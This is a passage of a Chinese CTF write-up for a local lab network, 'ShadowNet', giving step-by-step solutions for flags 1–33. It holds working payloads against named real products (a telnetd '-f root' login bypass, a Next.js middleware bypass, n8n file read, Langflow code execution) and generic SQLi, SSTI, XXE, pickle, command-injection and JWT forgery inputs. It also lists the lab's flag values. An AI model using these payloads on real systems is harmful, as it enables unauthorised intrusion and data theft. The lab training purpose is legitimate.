# ShadowNet 完整 Writeup

本文是 ShadowNet（96 容器 / 14 网络 / 103 动态 Flag / 满分 58,650）的完整解题记录。每一层网络一个一级标题，每一个 Flag 一个二级标题。

## 环境与使用说明

```bash
python3 scripts/deploy.py up
python3 writeup/main.py
```

`deploy.py up` 会构建并启动 96 个挑战服务、14 个隔离网络，并在 `http://127.0.0.1:18090` 启动本地 judge。`writeup/main.py` 按本文顺序从 L1 跑到 L9、n9v 和 4 个分支站点，最后自动注册 judge 并提交全部 103 个 Flag。

脚本按网络拆分：

- `writeup/common.py`：HTTP、网关令牌链、逐层 CONNECT、标准挑战流程、judge 提交。
- `writeup/l1.py` … `writeup/l9.py`：9 层主线及各自真实产品。
- `writeup/n9v.py`：隐藏核心区 9 个 Flag。
- `writeup/nb1.py` … `writeup/nb4.py`：4 个分支站点。
- `writeup/main.py`：总入口，按 n1 → n9 → n9v → nb1…nb4 执行。

- 三个公开入口：`http://127.0.0.1:8000`（门户）、`http://127.0.0.1:8001`（合作伙伴网关）、`telnet 127.0.0.1 2323`。
- 动态 Flag：`flags/flag01.txt` … `flags/flag103.txt` 在部署时随机生成；本文中的 Flag 值来自本次实测，重新部署后会变化。
- 标准服务的通用流程：`GET /docs` → `GET <业务路径>` 取得 `instance`/`check` → `GET <check>` 取得 `context`/`proof`/`material`/`binding` → 带 `X-Challenge-Context`、`X-Challenge-Proof` 和 binding 调用 `instance`。
- 跨层：每层通过上一层网关 `POST /gateway/proxy`，携带 `X-Jump-Token` 和精确的下一层 DNS 名称；原始 TCP 使用逐层 `CONNECT`。下一层令牌由该层 reveal Flag 在兄弟 Flag 尚未解出时先返回 Flag、兄弟解出后重放才带 `jump_token`。
- 分支站点：通过对应路由器（`b1-router`/`b4-router`/`b3-router`/`b2-router`）进入；分支题目不走 `/__challenge`，按各题 handler 返回的 `context` 和实例材料逐步交互。

本次实测结果：**103/103 Flag 全部解出**，本地 judge 接收 **103/103**，总分 **58,650**。

---

# n1 外部网络（DMZ）

## flag01 · l1-telnet · telnetd_cve_2026_24061（200 分）

- 目标服务：`l1-telnet`
- 入口路径：`telnet :2323`
- 类型：真实产品 / 自研业务
- 实测 Flag：`flag{4b026975-4181-42d2-8eca-e716f89b09ed}`

目标 `l1-telnet:2323`，GNU InetUtils telnetd 的 `NEW-ENVIRON` 参数注入（CVE-2026-24061）。

1. 连接 `127.0.0.1:2323`，对服务端的 `DO 24/32/39` 回复 `WILL`，其余 `DO` 回复 `WONT`。
2. 收到 `SB 39 SEND` 后发送：
   `IAC SB NEW-ENVIRON IS VAR "USER" VALUE "-f root" IAC SE`
3. telnetd 把 `USER` 展开进 `/bin/login -p -h %h %?u{-f %u}{%U}`；`USER` 为 `-f root` 时参数被分词为 `-f root`，于是跳过认证得到 root shell。
4. 在 shell 执行 `cat /answers/flag01`。

对应脚本：`writeup/l1.py` 的 `solve_telnet()`。

## flag02 · l1-portal · jwt_none（200 分）

- 目标服务：`l1-portal`
- 入口路径：`/api/admin`
- 类型：标准运行时服务
- 实测 Flag：`flag{0e9724bd-db87-4450-a590-f6d1807c20ec}`

1. 通过本层入口或上一层网关访问 `l1-portal` 的 `/docs`，确认业务路径 `/api/admin`。
2. `GET /api/admin` 取得当前实例的 `instance` 和 `check`。
3. `GET <check>` 取得 `context`、`proof`、`material` 和 `binding`。
4. 调用 `instance` 时携带 `X-Challenge-Context`、`X-Challenge-Proof`，并把 binding 的 `param=value` 加到查询串；然后执行下面的关键载荷。

```http
GET <instance>?<binding_param>=<binding_value>
Authorization: Bearer <header {"alg":"none"} + payload {"role":"admin","sub":"<guide.jwt_sub>"}>
```

对应脚本：`writeup/common.py` 的 `solve_standard()` 与 `writeup/l1.py` 的 `solve()`，kind=`jwt_none`。

## flag03 · l1-portal · ssrf（200 分）

- 目标服务：`l1-portal`
- 入口路径：`/api/proxy`
- 类型：标准运行时服务
- 实测 Flag：`flag{8c2fff37-e7b9-47d3-8255-aa940028bced}`

1. 通过本层入口或上一层网关访问 `l1-portal` 的 `/docs`，确认业务路径 `/api/proxy`。
2. `GET /api/proxy` 取得当前实例的 `instance` 和 `check`。
3. `GET <check>` 取得 `context`、`proof`、`material` 和 `binding`。
4. 调用 `instance` 时携带 `X-Challenge-Context`、`X-Challenge-Proof`，并把 binding 的 `param=value` 加到查询串；然后执行下面的关键载荷。

```http
GET <instance>?url=http://127.0.0.1:8000/internal/flag/<fid>&probe=<guide.probe>&<binding_param>=<binding_value>
  # SSRF 处理器会为该内网请求补上 X-Internal-Key / X-Internal-Flag 头部。
```

对应脚本：`writeup/common.py` 的 `solve_standard()` 与 `writeup/l1.py` 的 `solve()`，kind=`ssrf`。

## flag04 · l1-sso-docs · idor（200 分）

- 目标服务：`l1-sso-docs`
- 入口路径：`/api/documents`
- 类型：标准运行时服务
- 实测 Flag：`flag{f5983854-8cd1-4555-bd41-be445f7afbb9}`

1. 通过本层入口或上一层网关访问 `l1-sso-docs` 的 `/docs`，确认业务路径 `/api/documents`。
2. `GET /api/documents` 取得当前实例的 `instance` 和 `check`。
3. `GET <check>` 取得 `context`、`proof`、`material` 和 `binding`。
4. 调用 `instance` 时携带 `X-Challenge-Context`、`X-Challenge-Proof`，并把 binding 的 `param=value` 加到查询串；然后执行下面的关键载荷。

```http
GET <instance>?id=<guide.doc_id>&<binding_param>=<binding_value>
```

对应脚本：`writeup/common.py` 的 `solve_standard()` 与 `writeup/l1.py` 的 `solve()`，kind=`idor`。

## flag05 · l1-sso-docs · path_traversal（200 分）

- 目标服务：`l1-sso-docs`
- 入口路径：`/api/export`
- 类型：标准运行时服务
- 实测 Flag：`flag{07683a38-44c3-4eb2-9d66-3c35ddabb070}`

1. 通过本层入口或上一层网关访问 `l1-sso-docs` 的 `/docs`，确认业务路径 `/api/export`。
2. `GET /api/export` 取得当前实例的 `instance` 和 `check`。
3. `GET <check>` 取得 `context`、`proof`、`material` 和 `binding`。
4. 调用 `instance` 时携带 `X-Challenge-Context`、`X-Challenge-Proof`，并把 binding 的 `param=value` 加到查询串；然后执行下面的关键载荷。

```http
GET <instance>?file=../../answers/<fid>&tag=<guide.path_tag>&<binding_param>=<binding_value>
```

对应脚本：`writeup/common.py` 的 `solve_standard()` 与 `writeup/l1.py` 的 `solve()`，kind=`path_traversal`。

## flag06 · l1-sso · cmdi（200 分）

- 目标服务：`l1-sso`
- 入口路径：`/api/diag`
- 类型：标准运行时服务
- 实测 Flag：`flag{0f39bc1d-6aaf-45d1-a233-aaf4dc598467}`

1. 通过本层入口或上一层网关访问 `l1-sso` 的 `/docs`，确认业务路径 `/api/diag`。
2. `GET /api/diag` 取得当前实例的 `instance` 和 `check`。
3. `GET <check>` 取得 `context`、`proof`、`material` 和 `binding`。
4. 调用 `instance` 时携带 `X-Challenge-Context`、`X-Challenge-Proof`，并把 binding 的 `param=value` 加到查询串；然后执行下面的关键载荷。

```http
GET <instance>?host=<guide.diag_probe>;cat /answers/<fid>&<binding_param>=<binding_value>
```

对应脚本：`writeup/common.py` 的 `solve_standard()` 与 `writeup/l1.py` 的 `solve()`，kind=`cmdi`。

## flag07 · l1-jump · ssti（200 分）

- 目标服务：`l1-jump`
- 入口路径：`/api/render`
- 类型：标准运行时服务
- 实测 Flag：`flag{6a50c378-492c-43d9-88c2-c224e85491eb}`

1. 通过本层入口或上一层网关访问 `l1-jump` 的 `/docs`，确认业务路径 `/api/render`。
2. `GET /api/render` 取得当前实例的 `instance` 和 `check`。
3. `GET <check>` 取得 `context`、`proof`、`material` 和 `binding`。
4. 调用 `instance` 时携带 `X-Challenge-Context`、`X-Challenge-Proof`，并把 binding 的 `param=value` 加到查询串；然后执行下面的关键载荷。

```http
GET <instance>?name={{config['flag']}}&<binding_param>=<binding_value>
```

对应脚本：`writeup/common.py` 的 `solve_standard()` 与 `writeup/l1.py` 的 `solve()`，kind=`ssti`。

## flag08 · l1-jump · sqli_blind（450 分）

- 目标服务：`l1-jump`
- 入口路径：`/api/audit`
- 类型：标准运行时服务
- 实测 Flag：`flag{85bfeb0e-1c9e-41e0-abe1-c0f999438a31}`

1. 通过本层入口或上一层网关访问 `l1-jump` 的 `/docs`，确认业务路径 `/api/audit`。
2. `GET /api/audit` 取得当前实例的 `instance` 和 `check`。
3. `GET <check>` 取得 `context`、`proof`、`material` 和 `binding`。
4. 调用 `instance` 时携带 `X-Challenge-Context`、`X-Challenge-Proof`，并把 binding 的 `param=value` 加到查询串；然后执行下面的关键载荷。

```http
  # 布尔盲注：id 参数与 items.id 比较，返回 {"ok":true/false}
id=0 OR unicode(substr((SELECT value FROM "<guide.table>"),<pos>,1)) > <mid>
  # 对 pos=1..42 做二分查找，恢复完整 flag{...}。
```

对应脚本：`writeup/common.py` 的 `solve_standard()` 与 `writeup/l1.py` 的 `solve()`，kind=`sqli_blind`。

## flag09 · l1-jump · jwt_kid（450 分）

- 目标服务：`l1-jump`
- 入口路径：`/api/admin`
- 类型：标准运行时服务
- 实测 Flag：`flag{527ce394-1356-4ffa-9112-8043b59684f5}`
- 特殊：本 Flag 是下一层令牌签发点；先解出同服务其他非盲注 Flag，再重放本请求，响应中会出现 `jump_token`。

1. 通过本层入口或上一层网关访问 `l1-jump` 的 `/docs`，确认业务路径 `/api/admin`。
2. `GET /api/admin` 取得当前实例的 `instance` 和 `check`。
3. `GET <check>` 取得 `context`、`proof`、`material` 和 `binding`。
4. 调用 `instance` 时携带 `X-Challenge-Context`、`X-Challenge-Proof`，并把 binding 的 `param=value` 加到查询串；然后执行下面的关键载荷。

```http
header={"alg":"HS256","kid":"<guide.kid>"}; payload={"role":"admin"}
  # kid 指向 /dev/null，读取密钥失败后按空字节串计算 HMAC-SHA256
Authorization: Bearer <header_b64>.<payload_b64>.<hmac_sha256(empty, header_b64.payload_b64)>
```

对应脚本：`writeup/common.py` 的 `solve_standard()` 与 `writeup/l1.py` 的 `solve()`，kind=`jwt_kid`。

---

# n2 办公网络

## flag10 · l2-docs · xxe（200 分）

- 目标服务：`l2-docs`
- 入口路径：`/api/import`
- 类型：标准运行时服务
- 实测 Flag：`flag{272591ee-1d61-4453-b32f-fb104c51f2bd}`

1. 通过本层入口或上一层网关访问 `l2-docs` 的 `/docs`，确认业务路径 `/api/import`。
2. `GET /api/import` 取得当前实例的 `instance` 和 `check`。
3. `GET <check>` 取得 `context`、`proof`、`material` 和 `binding`。
4. 调用 `instance` 时携带 `X-Challenge-Context`、`X-Challenge-Proof`，并把 binding 的 `param=value` 加到查询串；然后执行下面的关键载荷。

```http
POST <instance>        Content-Type: application/xml
<?xml version="1.0"?>
<!DOCTYPE x [<!ENTITY <guide.entity> SYSTEM "file:///answers/<fid>">]>
<x>&<guide.entity>;</x>
```

对应脚本：`writeup/common.py` 的 `solve_standard()` 与 `writeup/l2.py` 的 `solve()`，kind=`xxe`。

## flag11 · l2-n8n · n8n_form_file_read（200 分）

- 目标服务：`l2-n8n`
- 入口路径：`/form/vulnerable-form`
- 类型：真实产品 / 自研业务
- 实测 Flag：`flag{24a64e92-b0f0-4492-8108-30c67c734abe}`

目标 `l2-n8n:5678`，n8n Form Webhook 的 Content-Type 混淆（CVE-2026-21858）。

```http
POST /form/vulnerable-form HTTP/1.1
Content-Type: application/json

{"data":{},"files":{"document":{"filepath":"/answers/flag11","originalFilename":"x.txt","mimetype":"text/plain","size":1}}}
```

工作流的 Respond to Webhook 节点返回文件内容，即 Flag。

对应脚本：`writeup/l2.py` 的 `solve_n8n()`。

## flag12 · l2-docs · ldap（200 分）

- 目标服务：`l2-docs`
- 入口路径：`/directory`
- 类型：标准运行时服务
- 实测 Flag：`flag{95c2c364-d6fd-42e5-a003-c9ae6a122baa}`

1. 通过本层入口或上一层网关访问 `l2-docs` 的 `/docs`，确认业务路径 `/directory`。
2. `GET /directory` 取得当前实例的 `instance` 和 `check`。
3. `GET <check>` 取得 `context`、`proof`、`material` 和 `binding`。
4. 调用 `instance` 时携带 `X-Challenge-Context`、`X-Challenge-Proof`，并把 binding 的 `param=value` 加到查询串；然后执行下面的关键载荷。

```http
GET <instance>?uid=*)(uid=<guide.jwt_sub>*&password=x&<binding_param>=<binding_value>
```

对应脚本：`writeup/common.py` 的 `solve_standard()` 与 `writeup/l2.py` 的 `solve()`，kind=`ldap`。

## flag13 · l2-mail · mass_assignment（200 分）

- 目标服务：`l2-mail`
- 入口路径：`/api/profile`
- 类型：标准运行时服务
- 实测 Flag：`flag{4928b332-a813-43ef-95b9-2dd86364def2}`

1. 通过本层入口或上一层网关访问 `l2-mail` 的 `/docs`，确认业务路径 `/api/profile`。
2. `GET /api/profile` 取得当前实例的 `instance` 和 `check`。
3. `GET <check>` 取得 `context`、`proof`、`material` 和 `binding`。
4. 调用 `instance` 时携带 `X-Challenge-Context`、`X-Challenge-Proof`，并把 binding 的 `param=value` 加到查询串；然后执行下面的关键载荷。

```http
POST <instance>        Content-Type: application/json
{"role":"<guide.role>"}
```

对应脚本：`writeup/common.py` 的 `solve_standard()` 与 `writeup/l2.py` 的 `solve()`，kind=`mass_assignment`。

## flag14 · l2-mail · graphql（200 分）

- 目标服务：`l2-mail`
- 入口路径：`/graphql`
- 类型：标准运行时服务
- 实测 Flag：`flag{87d71874-2a9d-4999-adcf-9ad334773896}`

1. 通过本层入口或上一层网关访问 `l2-mail` 的 `/docs`，确认业务路径 `/graphql`。
2. `GET /graphql` 取得当前实例的 `instance` 和 `check`。
3. `GET <check>` 取得 `context`、`proof`、`material` 和 `binding`。
4. 调用 `instance` 时携带 `X-Challenge-Context`、`X-Challenge-Proof`，并把 binding 的 `param=value` 加到查询串；然后执行下面的关键载荷。

```http
POST <instance>        Content-Type: application/json, X-Role: admin
{"query":"query { admin { <guide.graph_field> } }"}
```

对应脚本：`writeup/common.py` 的 `solve_standard()` 与 `writeup/l2.py` 的 `solve()`，kind=`graphql`。

## flag15 · l2-mail · hardcoded_secret（200 分）

- 目标服务：`l2-mail`
- 入口路径：`/api/console`
- 类型：标准运行时服务
- 实测 Flag：`flag{4e5cbdfd-bbb8-4504-b0b3-14086e418a7c}`
- 特殊：本 Flag 是下一层令牌签发点；先解出同服务其他非盲注 Flag，再重放本请求，响应中会出现 `jump_token`。

1. 通过本层入口或上一层网关访问 `l2-mail` 的 `/docs`，确认业务路径 `/api/console`。
2. `GET /api/console` 取得当前实例的 `instance` 和 `check`。
3. `GET <check>` 取得 `context`、`proof`、`material` 和 `binding`。
4. 调用 `instance` 时携带 `X-Challenge-Context`、`X-Challenge-Proof`，并把 binding 的 `param=value` 加到查询串；然后执行下面的关键载荷。

```http
GET <instance>/app.js
  # 从 JS 中取出 API_TOKEN="..."
GET <instance>/admin?token=<API_TOKEN>
```

对应脚本：`writeup/common.py` 的 `solve_standard()` 与 `writeup/l2.py` 的 `solve()`，kind=`hardcoded_secret`。

## flag16 · l2-wiki · pickle（450 分）

- 目标服务：`l2-wiki`
- 入口路径：`/api/object`
- 类型：标准运行时服务
- 实测 Flag：`flag{d5e6cf77-9e5c-4aa4-909f-8e40a31dd6d2}`

1. 通过本层入口或上一层网关访问 `l2-wiki` 的 `/docs`，确认业务路径 `/api/object`。
2. `GET /api/object` 取得当前实例的 `instance` 和 `check`。
3. `GET <check>` 取得 `context`、`proof`、`material` 和 `binding`。
4. 调用 `instance` 时携带 `X-Challenge-Context`、`X-Challenge-Proof`，并把 binding 的 `param=value` 加到查询串；然后执行下面的关键载荷。

```http
POST <instance>        Content-Type: application/json
{"blob":"<python pickle 的 base64>"}
  # 对象 __reduce__ 调用 subprocess.check_output(["sh","-c","cat /answers/<fid> # <guide.marker>"])
  # 原始 pickle 字节中必须包含 marker 字符串。
```

对应脚本：`writeup/common.py` 的 `solve_standard()` 与 `writeup/l2.py` 的 `solve()`，kind=`pickle`。

## flag17 · l2-wiki-archive · race（450 分）

- 目标服务：`l2-wiki-archive`
- 入口路径：`/api/coupon`
- 类型：标准运行时服务
- 实测 Flag：`flag{94c30a5e-8a3e-4a84-bbb9-db87e053c145}`

1. 通过本层入口或上一层网关访问 `l2-wiki-archive` 的 `/docs`，确认业务路径 `/api/coupon`。
2. `GET /api/coupon` 取得当前实例的 `instance` 和 `check`。
3. `GET <check>` 取得 `context`、`proof`、`material` 和 `binding`。
4. 调用 `instance` 时携带 `X-Challenge-Context`、`X-Challenge-Proof`，并把 binding 的 `param=value` 加到查询串；然后执行下面的关键载荷。

```http
  # 并发发起 4 个请求；处理器 sleep 0.08 秒后再消费优惠券
GET <instance>?code=<guide.race_code>  (并发 4 次)
  # 第二个请求拿到 granted>=2 与 flag。
```

对应脚本：`writeup/common.py` 的 `solve_standard()` 与 `writeup/l2.py` 的 `solve()`，kind=`race`。

## flag18 · l2-wiki-archive · zip_symlink（450 分）

- 目标服务：`l2-wiki-archive`
- 入口路径：`/archive`
- 类型：标准运行时服务
- 实测 Flag：`flag{f8cdc1ee-952b-4208-b5ca-e06d4b2d2226}`

1. 通过本层入口或上一层网关访问 `l2-wiki-archive` 的 `/docs`，确认业务路径 `/archive`。
2. `GET /archive` 取得当前实例的 `instance` 和 `check`。
3. `GET <check>` 取得 `context`、`proof`、`material` 和 `binding`。
4. 调用 `instance` 时携带 `X-Challenge-Context`、`X-Challenge-Proof`，并把 binding 的 `param=value` 加到查询串；然后执行下面的关键载荷。

```http
POST <instance>        Content-Type: application/json
{"zip_b64":"<包含符号链接 <guide.zip_name> -> /answers/<fid> 的 zip>"}
GET <instance>/files?name=<guide.zip_name>
```

对应脚本：`writeup/common.py` 的 `solve_standard()` 与 `writeup/l2.py` 的 `solve()`，kind=`zip_symlink`。

---

# n3 业务网络

## flag19 · l3-next · next_middleware_bypass（200 分）

- 目标服务：`l3-next`
- 入口路径：`/`
- 类型：真实产品 / 自研业务
- 实测 Flag：`flag{c567081d-4571-4e0f-a4a1-f8cac5debfc4}`

目标 `l3-next:3000`，Next.js 15.2.2 中间件绕过（CVE-2025-29927）。

```http
GET / HTTP/1.1
x-middleware-subrequest: middleware:middleware:middleware:middleware:middleware
```

跳过 `middleware.js` 的登录重定向，页面 `<code>` 中显示 `/answers/flag19` 的内容。

对应脚本：`writeup/l3.py` 的 `solve_next()`。

## flag20 · l3-api · log_injection（200 分）

- 目标服务：`l3-api`
- 入口路径：`/audit`
- 类型：标准运行时服务
- 实测 Flag：`flag{6f653646-2366-4bf3-a07f-e1d83690f265}`

1. 通过本层入口或上一层网关访问 `l3-api` 的 `/docs`，确认业务路径 `/audit`。
2. `GET /audit` 取得当前实例的 `instance` 和 `check`。
3. `GET <check>` 取得 `context`、`proof`、`material` 和 `binding`。
4. 调用 `instance` 时携带 `X-Challenge-Context`、`X-Challenge-Proof`，并把 binding 的 `param=value` 加到查询串；然后执行下面的关键载荷。

```http
POST <instance>/log     Content-Type: application/json
{"msg":"<guide.marker>"}
GET <instance>/verify
```

对应脚本：`writeup/common.py` 的 `solve_standard()` 与 `writeup/l3.py` 的 `solve()`，kind=`log_injection`。

## flag21 · l3-shop · business_logic（200 分）

- 目标服务：`l3-shop`
- 入口路径：`/checkout`
- 类型：真实产品 / 自研业务
- 实测 Flag：`flag{6308e9a5-4ed8-4265-aabe-bfa10a6d57b8}`

目标 `l3-shop:5000`，优惠券重复叠加业务逻辑漏洞。

1. `POST /register` 注册随机用户，`POST /login` 取 `session_token`。
2. 之后请求带 `X-Session: <session_token>`。
3. `POST /cart` 加入 `product_id=3`（Audit Appliance，1499 元）。
4. `POST /coupon` 重复提交 15 次 `SAVE100`（每次减 100，共减 1500）。
5. `POST /<route>/checkout`（route 从 `/checkout` 的 business entry 获取）提交订单。
6. `total` 变成 0 且购物车包含商品 3，`note` 返回 `/answers/flag21`。

对应脚本：`writeup/l3.py` 的 `solve_shop()`。

## flag22 · l3-files · exposed_backup（200 分）

- 目标服务：`l3-files`
- 入口路径：`/backup`
- 类型：标准运行时服务
- 实测 Flag：`flag{b077dce5-83b5-491b-be4b-a8f5a4b4d295}`

1. 通过本层入口或上一层网关访问 `l3-files` 的 `/docs`，确认业务路径 `/backup`。
2. `GET /backup` 取得当前实例的 `instance` 和 `check`。
3. `GET <check>` 取得 `context`、`proof`、`material` 和 `binding`。
4. 调用 `instance` 时携带 `X-Challenge-Context`、`X-Challenge-Proof`，并把 binding 的 `param=value` 加到查询串；然后执行下面的关键载荷。

```http
GET <instance>/download?name=<guide.backup>
  # 返回 archive_b64；base64 解码后解 tar.gz，读 manifest.txt 中的 flag=...
```

对应脚本：`writeup/common.py` 的 `solve_standard()` 与 `writeup/l3.py` 的 `solve()`，kind=`exposed_backup`。

## flag23 · l3-files · nosql（200 分）

- 目标服务：`l3-files`
- 入口路径：`/auth`
- 类型：标准运行时服务
- 实测 Flag：`flag{08622655-0b1e-409b-8a5b-655e28b188ee}`

1. 通过本层入口或上一层网关访问 `l3-files` 的 `/docs`，确认业务路径 `/auth`。
2. `GET /auth` 取得当前实例的 `instance` 和 `check`。
3. `GET <check>` 取得 `context`、`proof`、`material` 和 `binding`。
4. 调用 `instance` 时携带 `X-Challenge-Context`、`X-Challenge-Proof`，并把 binding 的 `param=value` 加到查询串；然后执行下面的关键载荷。

```http
POST <instance>        Content-Type: application/json
{"<guide.u_field>":{"$ne":null},"<guide.p_field>":{"$ne":null}}
```

对应脚本：`writeup/common.py` 的 `solve_standard()` 与 `writeup/l3.py` 的 `solve()`，kind=`nosql`。

## flag24 · l3-files · oauth_code_leak（450 分）

- 目标服务：`l3-files`
- 入口路径：`/oauth`
- 类型：标准运行时服务
- 实测 Flag：`flag{1d7c74a9-7714-490c-9a23-4f446775b856}`

1. 通过本层入口或上一层网关访问 `l3-files` 的 `/docs`，确认业务路径 `/oauth`。
2. `GET /oauth` 取得当前实例的 `instance` 和 `check`。
3. `GET <check>` 取得 `context`、`proof`、`material` 和 `binding`。
4. 调用 `instance` 时携带 `X-Challenge-Context`、`X-Challenge-Proof`，并把 binding 的 `param=value` 加到查询串；然后执行下面的关键载荷。

```http
GET <instance>/authorize?client_id=<guide.client_id>&state=x   -> code
GET <instance>/token?client_secret=<guide.client_secret>&code=<code> -> access_token
GET <instance>/admin?access_token=<access_token>
```

对应脚本：`writeup/common.py` 的 `solve_standard()` 与 `writeup/l3.py` 的 `solve()`，kind=`oauth_code_leak`。

## flag25 · l3-mq · cert_misissue（450 分）

- 目标服务：`l3-mq`
- 入口路径：`/pki`
- 类型：标准运行时服务
- 实测 Flag：`flag{45491129-dc41-400a-9b51-c151359a40c3}`

1. 通过本层入口或上一层网关访问 `l3-mq` 的 `/docs`，确认业务路径 `/pki`。
2. `GET /pki` 取得当前实例的 `instance` 和 `check`。
3. `GET <check>` 取得 `context`、`proof`、`material` 和 `binding`。
4. 调用 `instance` 时携带 `X-Challenge-Context`、`X-Challenge-Proof`，并把 binding 的 `param=value` 加到查询串；然后执行下面的关键载荷。

```http
POST <instance>/sign   Content-Type: application/json
{"cn":"<guide.cn>"}  -> sig
GET <instance>/admin?cn=<guide.cn>&sig=<sig>
```

对应脚本：`writeup/common.py` 的 `solve_standard()` 与 `writeup/l3.py` 的 `solve()`，kind=`cert_misissue`。

## flag26 · l3-mq · kms_alias（450 分）

- 目标服务：`l3-mq`
- 入口路径：`/kms`
- 类型：标准运行时服务
- 实测 Flag：`flag{58aec23b-fb6c-418f-843b-3545ba808e3c}`
- 特殊：本 Flag 是下一层令牌签发点；先解出同服务其他非盲注 Flag，再重放本请求，响应中会出现 `jump_token`。

1. 通过本层入口或上一层网关访问 `l3-mq` 的 `/docs`，确认业务路径 `/kms`。
2. `GET /kms` 取得当前实例的 `instance` 和 `check`。
3. `GET <check>` 取得 `context`、`proof`、`material` 和 `binding`。
4. 调用 `instance` 时携带 `X-Challenge-Context`、`X-Challenge-Proof`，并把 binding 的 `param=value` 加到查询串；然后执行下面的关键载荷。

```http
GET <instance>?alias=<guide.alias>&<binding_param>=<binding_value>
  # guide.alias 形如 alias/../<label>，normpath 后命中 <guide.alias_target>。
```

对应脚本：`writeup/common.py` 的 `solve_standard()` 与 `writeup/l3.py` 的 `solve()`，kind=`kms_alias`。

## flag27 · l3-mq · db_link（450 分）

- 目标服务：`l3-mq`
- 入口路径：`/linked`
- 类型：标准运行时服务
- 实测 Flag：`flag{34bf58a1-929a-4df4-9723-8af1852bb96d}`

1. 通过本层入口或上一层网关访问 `l3-mq` 的 `/docs`，确认业务路径 `/linked`。
2. `GET /linked` 取得当前实例的 `instance` 和 `check`。
3. `GET <check>` 取得 `context`、`proof`、`material` 和 `binding`。
4. 调用 `instance` 时携带 `X-Challenge-Context`、`X-Challenge-Proof`，并把 binding 的 `param=value` 加到查询串；然后执行下面的关键载荷。

```http
GET <instance>?q=' UNION SELECT value FROM remote."<guide.remote_table>"-- &<binding_param>=<binding_value>
Header: <guide.header>: <guide.header_value>
```

对应脚本：`writeup/common.py` 的 `solve_standard()` 与 `writeup/l3.py` 的 `solve()`，kind=`db_link`。

---

# n4 运维网络

## flag28 · l4-bastion · sqli_union（200 分）

- 目标服务：`l4-bastion`
- 入口路径：`/api/search`
- 类型：标准运行时服务
- 实测 Flag：`flag{d32e88fc-4f3b-4746-9a99-6682adff8ce6}`

1. 通过本层入口或上一层网关访问 `l4-bastion` 的 `/docs`，确认业务路径 `/api/search`。
2. `GET /api/search` 取得当前实例的 `instance` 和 `check`。
3. `GET <check>` 取得 `context`、`proof`、`material` 和 `binding`。
4. 调用 `instance` 时携带 `X-Challenge-Context`、`X-Challenge-Proof`，并把 binding 的 `param=value` 加到查询串；然后执行下面的关键载荷。

```http
GET <instance>?q=' UNION SELECT value FROM "<guide.table>"-- &<binding_param>=<binding_value>
```

对应脚本：`writeup/common.py` 的 `solve_standard()` 与 `writeup/l4.py` 的 `solve()`，kind=`sqli_union`。

## flag29 · l4-bastion · path_traversal（200 分）

- 目标服务：`l4-bastion`
- 入口路径：`/api/export`
- 类型：标准运行时服务
- 实测 Flag：`flag{246cdbb9-be3b-412e-88a2-e26d365f9abe}`

1. 通过本层入口或上一层网关访问 `l4-bastion` 的 `/docs`，确认业务路径 `/api/export`。
2. `GET /api/export` 取得当前实例的 `instance` 和 `check`。
3. `GET <check>` 取得 `context`、`proof`、`material` 和 `binding`。
4. 调用 `instance` 时携带 `X-Challenge-Context`、`X-Challenge-Proof`，并把 binding 的 `param=value` 加到查询串；然后执行下面的关键载荷。

```http
GET <instance>?file=../../answers/<fid>&tag=<guide.path_tag>&<binding_param>=<binding_value>
```

对应脚本：`writeup/common.py` 的 `solve_standard()` 与 `writeup/l4.py` 的 `solve()`，kind=`path_traversal`。

## flag30 · l4-bastion · idor（200 分）

- 目标服务：`l4-bastion`
- 入口路径：`/api/documents`
- 类型：标准运行时服务
- 实测 Flag：`flag{9adc3074-4453-4e4e-844a-ee17799e108f}`

1. 通过本层入口或上一层网关访问 `l4-bastion` 的 `/docs`，确认业务路径 `/api/documents`。
2. `GET /api/documents` 取得当前实例的 `instance` 和 `check`。
3. `GET <check>` 取得 `context`、`proof`、`material` 和 `binding`。
4. 调用 `instance` 时携带 `X-Challenge-Context`、`X-Challenge-Proof`，并把 binding 的 `param=value` 加到查询串；然后执行下面的关键载荷。

```http
GET <instance>?id=<guide.doc_id>&<binding_param>=<binding_value>
```

对应脚本：`writeup/common.py` 的 `solve_standard()` 与 `writeup/l4.py` 的 `solve()`，kind=`idor`。

## flag31 · l4-langflow · langflow_validate_code（200 分）

- 目标服务：`l4-langflow`
- 入口路径：`/api/v1/validate/code`
- 类型：真实产品 / 自研业务
- 实测 Flag：`flag{df9fa39e-e4d7-480f-894e-359184943466}`

目标 `l4-langflow:7860`，Langflow 1.2.0 `validate/code` 代码执行（CVE-2025-3248）。

```http
POST /api/v1/validate/code HTTP/1.1
Content-Type: application/json

{"code":"def d(f):\n    import os\n    raise Exception(os.popen('cat /answers/flag31').read())\n@d\ndef g():\n    pass\n"}
```

校验器在解析函数定义时执行装饰器，异常消息进入 `function.errors`，其中包含 Flag。

对应脚本：`writeup/l4.py` 的 `solve_langflow()`。

## flag32 · l4-monitor · ssrf（450 分）

- 目标服务：`l4-monitor`
- 入口路径：`/api/fetch`
- 类型：标准运行时服务
- 实测 Flag：`flag{32f81834-ff49-4577-9c0e-7a6f4fb103dd}`

1. 通过本层入口或上一层网关访问 `l4-monitor` 的 `/docs`，确认业务路径 `/api/fetch`。
2. `GET /api/fetch` 取得当前实例的 `instance` 和 `check`。
3. `GET <check>` 取得 `context`、`proof`、`material` 和 `binding`。
4. 调用 `instance` 时携带 `X-Challenge-Context`、`X-Challenge-Proof`，并把 binding 的 `param=value` 加到查询串；然后执行下面的关键载荷。

```http
GET <instance>?url=http://127.0.0.1:8000/internal/flag/<fid>&probe=<guide.probe>&<binding_param>=<binding_value>
  # SSRF 处理器会为该内网请求补上 X-Internal-Key / X-Internal-Flag 头部。
```

对应脚本：`writeup/common.py` 的 `solve_standard()` 与 `writeup/l4.py` 的 `solve()`，kind=`ssrf`。

## flag33 · l4-monitor · ssti（450 分）

- 目标服务：`l4-monitor`
- 入口路径：`/api/render`
- 类型：标准运行时服务
- 实测 Flag：`flag{07208b66-6285-4528-8f2d-1e211825cd1d}`

1. 通过本层入口或上一层网关访问 `l4-monitor` 的 `/docs`，确认业务路径 `/api/render`。
2. `GET /api/render` 取得当前实例的 `instance` 和 `check`。
3. `GET <check>` 取得 `context`、`proof`、`material` 和 `binding`。
4. 调用 `instance` 时携带 `X-Challenge-Context`、`X-Challenge-Proof`，并把 binding 的 `param=value` 加到查询串；然后执行下面的关键载荷。

```http
GET <instance>?name={{config['flag']}}&<binding_param>=<binding_value>
```

对应脚本：`writeup/common.py` 的 `solve_standard()` 与 `writeup/l4.py` 的 `solve()`，kind=`ssti`。

## flag34 · l4-scheduler · jwt_none（450 分）

- 目标服务：`l4-scheduler`
